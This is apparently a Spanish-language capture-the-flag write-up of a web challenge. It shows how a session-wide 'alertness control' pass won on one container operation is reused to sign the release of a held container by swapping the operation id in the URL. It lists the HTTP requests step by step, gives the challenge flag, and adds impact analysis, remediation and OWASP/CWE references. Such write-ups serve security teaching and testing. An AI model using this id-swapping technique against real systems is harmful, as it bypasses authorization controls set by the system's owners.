# Reto cid 51 · Web · «Niebla: Puerto Bruma» (100 pts)

- **Evento:** CTF Noche Bug-ena de VDP.DO · Grupo AREPATECH
- **Copia del grupo:** `https://41f3b164a341.vpd.do`
- **Cuenta demo:** `operador` (Nelson Riascos)
- **Regla rota:** Procedimiento («Un contenedor retenido no sale hasta que pase la inspección») —
  el contenedor **retenido `LB-8414`** (BRUM 481697-1, «Carga por inspeccionar») salió **sin que
  supervisión lo autorizara**.
- **Marca / flag:** `VDP{lote7_h01_7i5tj29tq9fpt1}`

---

## 01 Resumen

Puerto Bruma no deja salir un contenedor sin la **firma del operador de turno**, y para firmar hay que
superar antes un **control de alerta** de 12 rondas (cada una, una imagen con una frase y 9 dibujos;
tocar el dibujo que cumple la frase en menos de 5 s; se perdonan 2 fallos). Tras superar el control,
el servidor habilita una ventana de **90 s para firmar una salida**.

El contenedor **`LB-8414`** está **retenido por inspección** y su ficha no muestra el widget de control:
*«Contenedor retenido por inspección. Su control se abre en la consola de supervisión.»*
`POST /operaciones/LB-8414/control` sí se rechaza (la retención se valida al **iniciar** el control),
pero `GET /operaciones/LB-8414/acta` devuelve `409` («todavía no tiene acta: falta liberarla»).

**El fallo:** el pase del control de alerta se guarda en la **sesión del servidor** y **no queda ligado
a la operación**. Las rutas del control (`POST /pulso/ronda`, `POST /pulso/toque`) no llevan el id de
operación; el id viaja únicamente en la URL de la firma (`POST /operaciones/<op>/firmar`). El servidor
**no revalida** en la firma (a) que el pase corresponda a esa operación ni (b) que la operación sea
liberable (no `retenida`).

Por tanto:

1. Se inicia el control en una operación **normal** (`LB-6654`, estado `lista`) y se superan las 12
   rondas (en la ejecución: **12/12, 0 fallos**).
2. Dentro de los 90 s, se envía la firma a `POST /operaciones/LB-8414/firmar` cambiando el id en la
   URL (el formulario real de `LB-6654` solo envía `_csrf`).
3. El servidor acepta: `303 → /patio`; `LB-8414` pasa a **`liberada`** y su acta incluye la frase
   *«Control superado para LB-6654 … Contenedor retenido liberado sin control de supervisión»* y la
   **marca** del reto.

Es un **control de autorización no ligado al objeto** (authorization binding / confused deputy):
la restricción de «supervisión» existe en la interfaz (no pinta el control en la ficha del retenido y
`POST /operaciones/LB-8414/control` lo rechaza), pero **no se comprueba al firmar**.

---

## 02 Pasos para reproducir

> Sesión única de operador (`bruma_sesion`, cookie firmada de Flask; `uid=operador`) y su token CSRF
> (`data-csrf` de la página / hidden `_csrf`). Los cuerpos JSON usan `X-CSRF-Token` y
> `Accept: application/json`; la firma usa el formulario HTML clásico (`_csrf` + urlencoded).
> Base: `https://41f3b164a341.vpd.do`. Se omiten cookies y tokens.

### 0) Estado inicial (el retenido no puede salir)
```
POST /ingresar   usuario=operador & clave=<...> & _csrf=<...>   -> 303 /patio
GET  /patio
  data-operacion="LB-6654" data-estado="lista"
  data-operacion="LB-7415" data-estado="lista"
  data-operacion="LB-2799" data-estado="lista"
  data-operacion="LB-8414" data-estado="retenida"
  data-operacion="LB-5449" data-estado="lista"

GET  /operaciones/LB-8414
  -> "Contenedor retenido por inspección. Su control se abre en la consola de supervisión."
  -> NO renderiza el widget .pulso (no hay data-iniciar para esta operación)
GET  /operaciones/LB-8414/acta     -> 409 ("Esta operación todavía no tiene acta: falta liberarla.")
POST /operaciones/LB-8414/control  -> rechazado ("El control de un contenedor retenido se abre en la consola de supervisión.")
```

### 1) Iniciar el control de alerta en una operación NORMAL (`LB-6654`)
```
POST /operaciones/LB-6654/control
X-CSRF-Token: <csrf> · Content-Type: application/json · body: {}
  -> 200 {"estado":"viva","fallos":0,"permitidos":2,"ronda":0,"rondas":12}
```

### 2) Superar las 12 rondas del control de alerta
Por cada ronda (12 en total, 5 s por ronda, máx. 2 fallos):
```
POST /pulso/ronda    (JSON {})   -> 200 image/png (720x860) + cabecera X-Ronda: N
  La imagen trae una frase (arriba o abajo) y 9 dibujos en rejilla 3x3; hay que tocar el que la
  cumple (coordenadas normalizadas 0..1 respecto al canvas). Se lee la imagen y se calcula el
  centro de la celda correcta:
POST /pulso/toque    {"ronda":N,"x":0.500,"y":0.712}
  -> 200 {"estado":"viva","fallos":0,"permitidos":2,"ronda":N,"rondas":12}
```
En la ejecución registrada se completaron las 12 rondas sin fallos:
```
  x-ronda=1..12 -> ... -> {"estado":"ganada","fallos":0,"permitidos":2,"ronda":12,"rondas":12}
```
(El estado del control y el pase viven en la sesión; las rutas `/pulso/*` no reciben el id de
operación. El control se superó legítimamente; no se manipuló.)

### 3) Capturar el formulario de firma que aparece tras ganar en `LB-6654`
```
GET /operaciones/LB-6654   (dentro de los 90 s)
  -> formulario:  <form action="/operaciones/LB-6654/firmar" method="post">
                    <input type="hidden" name="_csrf" value="<csrf>">
                    <button>Firmar la salida</button>
                  </form>
  (el único campo que envía la consola al firmar es _csrf; el id de la operación va en la URL)
```

### 4) EXPLOTACIÓN — firmar el contenedor RETENIDO usando el pase de `LB-6654`
```
POST /operaciones/LB-8414/firmar
Cookie: bruma_sesion=<sesión del operador>
Content-Type: application/x-www-form-urlencoded
body: _csrf=<csrf>

  -> 303 See Other · Location: /patio      (aceptada; el servidor NO revalida que el pase sea de
                                            LB-8414 ni que LB-8414 esté retenida)
```
Verificación inmediata:
```
GET /patio
  data-operacion="LB-8414" data-estado="liberada"
  data-operacion="LB-6654" data-estado="lista"     <-- la operación normal sigue lista: el pase se usó para LB-8414

GET /operaciones/LB-8414/acta    -> 200
  Acta de liberación · Operación LB-8414 · Contenedor BRUM 481697-1 · Destino Zona de retención
  Liberado 22/12/2026, 13:24:20 · Firmó Nelson Riascos
  «Control superado para LB-6654»
  «Contenedor retenido liberado sin control de supervisión. Queda abierta la novedad con esta marca:
   VDP{lote7_h01_7i5tj29tq9fpt1}»
```

**Contraste (controles negativos):**
- `POST /operaciones/LB-8414/control` → rechazado: el control de un retenido solo se abre en la
  consola de supervisión.
- Firmar **sin** pase vigente (`POST /operaciones/<id>/firmar` con solo `_csrf`) → `409` «Falta un
  control de alerta vigente. Supéralo y firma antes de que venza.» (también para `LB-8414`).
- El acta evidencia la discrepancia: *«Control superado para LB-6654»* en la operación `LB-8414`.

Evidencia local (sanitizada): `evidencia/acta_LB8414.html` (acta con la marca), `evidencia/FLAG.txt`,
y el análisis en `analisis-frontend.md` / `analisis-logica.md`.

---

## 03 Impacto

- **Salida de un contenedor retenido sin autorización de supervisión (objetivo del reto).** La regla
  «Un contenedor retenido no sale hasta que pase la inspección» y el aviso «Su control se abre en la
  consola de supervisión» quedan anulados: basta superar el control de alerta en **cualquier**
  operación normal y reutilizar el pase para firmar el retenido.
- **Autorización no ligada al objeto (BOLA / confused deputy).** El pase de control es una condición
  de sesión («esta sesión superó un control hace < 90 s») que se acepta para cualquier id de
  operación controlado por el cliente en la URL. La operación firmada no es la que autorizó el
  control; el sistema lo hace constar en el acta («Control superado para LB-6654» sobre la operación
  `LB-8414`) y aun así libera.
- **La restricción de «retenido» es solo de interfaz.** No pintar el widget de control en la ficha
  del retenido (y rechazar `/control`) no sirve si `/firmar` no comprueba ni el estado de la
  operación ni la correspondencia del pase.
- **Integridad del control de alerta y de la trazabilidad.** El control se supera legítimamente, pero
  queda asociado a otra operación; las actas quedan inconsistentes y una operación en inspección
  puede salir del patio con la firma de un operador.
- **Severidad:** alta en el modelo del reto (cualquier contenedor retenido por inspección puede
  liberarse sin supervisión con la cuenta de operador); impacto operativo y de control interno.

---

## 04 Remediación sugerida

1. **Ligar el pase de control a la operación firmada.** Al superar el control, guardar en el estado
   del servidor el **id de la operación** para la que se ganó (`control_op = LB-6654`). En
   `POST /operaciones/<id>/firmar`, rechazar si `id != control_op`.
2. **Validar el estado de la operación en la firma**, no solo en la UI. Si la operación está
   `retenida` (requiere inspección/supervisión), la firma del operador debe rechazarse siempre; solo
   puede habilitarla una autorización explícita de supervisión registrada en servidor.
3. **No confiar el id de la operación a la URL como único vínculo.** Derivar el objeto a ejecutar del
   estado de la sesión/control o incluir un token firmado por el servidor (operación, vencimiento,
   nonce); o exigir un campo oculto firmado con la operación y verificarlo contra la sesión.
4. **Pase de un solo uso y consistencia en la constancia.** Consumir el pase de forma atómica; si el
   id firmado no coincide con el id del control, abortar y registrar la anomalía (el sistema ya
   muestra ambos datos en el acta) en lugar de ejecutar la salida.
5. **Endurecer `/control` y `/firmar` con la misma comprobación**: aplicar la regla «control de un
   retenido solo en consola de supervisión» / «retenido no sale hasta inspección» en ambas rutas.
6. **Pruebas de regresión:** superar control en la operación A y comprobar que `POST /operaciones/B/firmar`
   se rechaza; comprobar que una operación retenida no admite firma de operador ni aunque exista un
   pase vigente de otra operación.

---

## 05 Referencias

- OWASP API Security Top 10 (2023): **API1:2023 Broken Object Level Authorization** y
  **API5:2023 Broken Function Level Authorization** (el objeto/operación firmado no se corresponde con
  la autorización obtenida).
- OWASP Top 10 2021 — **A01:2021 Broken Access Control**.
- CWE-285: *Improper Authorization*; CWE-639: *Authorization Bypass Through User-Controlled Key*;
  CWE-441: *Confused Deputy*.
- Procedimiento del reto (`GET /procedimiento`): 12 rondas × 5 s, 2 fallos, 90 s para firmar, «solo
  una persona hace el control a la vez», 6 inicios/10 min, «Un contenedor retenido no sale hasta que
  pase la inspección».
